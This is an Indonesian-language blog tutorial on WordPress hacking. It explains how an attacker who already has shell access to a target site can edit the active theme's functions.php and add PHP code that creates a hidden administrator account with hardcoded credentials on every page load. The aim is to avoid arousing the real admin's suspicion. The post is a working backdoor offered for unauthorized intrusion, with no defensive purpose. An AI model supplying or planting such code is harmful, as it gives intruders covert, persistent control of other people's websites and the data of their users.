---
title: WordPress Add Admin without Login (Shell Backdoor)
date: '2020-12-11T14:22:00+07:00'
lastmod: '2021-02-04T13:11:26+07:00'
url: /wordpress-add-admin-without-login-shell-backdoor/
author: Danang Avan Maulana
categories:
- Backdoor
- Tutorials
tags: []
description: Bagi kalian para pemain wordpress hacking mungkin sudah banyak tau akan berbagai trik seperti membuat hidden shell, hidden…
wp_id: 2632
cover:
  image: Add-2Badmin-2Buser-2Bwithout-2Blogin-2Bwordpress.jpg
  alt: WordPress Add Admin without Login (Shell Backdoor)
  relative: true
authors:
- dalpan
---

[![](Add-2Badmin-2Buser-2Bwithout-2Blogin-2Bwordpress.jpg)](Add-2Badmin-2Buser-2Bwithout-2Blogin-2Bwordpress.jpg)

Bagi kalian para pemain wordpress hacking mungkin sudah banyak tau akan berbagai trik seperti membuat hidden shell, hidden uploader ataupun berbagai trik lainya untuk bisa mengelabuhi admin web tertentu. Untuk kali ini saya ingin menuliskan sedikit tips yang biasa saya lakukan setelah membuat hidden shell yakni menambahkan user wordpress dengan role administrator tanpa login secara menual menggunakan shell backdoor.

Jika menggunakan fitur dari berbagai shell backdoor tak lain hanya mereset sebuah password admin asli web tersebut yang mana hanya akan membuat admin tersebut curiga. Maka dengan tips ini akan menjadi salah satu solusi.

Kita bisa memanfaatkan file *functions.php* yang ada pada folder theme yang aktif. edit file tersebut menggunakan shell backdoor. Ingat edit pada themes yang aktif, untuk melihatnya cukup view-source (ctrl+u) pada web target dan liat struktur style pertama yang dipanggil pada path /wp-content/themes/\*

Jika sudah ketemu, akses file functions.php menggunakan akses shell kalian

```
/wp-content/themes/{namathemes}/functions.php
```

Kemudian tambahkan code berikut :

```
function add_admin_acct(){
$login = 'tegalsec';
$passw = 'tegal1337';
$email = 'root@tegalsec.org';
if ( !username_exists( $login ) && !email_exists( $email ) ) {
$user_id = wp_create_user( $login, $passw, $email );
$user = new WP_User( $user_id );
$user->set_role( 'administrator' );
}
}
add_action('init','add_admin_acct');
```

[![](Add-2Badmin-2Bwordpress-2Bwithout-2Blogin.png)](Add-2Badmin-2Bwordpress-2Bwithout-2Blogin.png)

Setelah itu simpan kemudian akses halaman login website tersebut (target.com/wp-login.php) dengan user password yang sudah disimpan tadi.

cukup simple bukan, mungkin itu saja yang bisa saya jelaskan terima kasih.
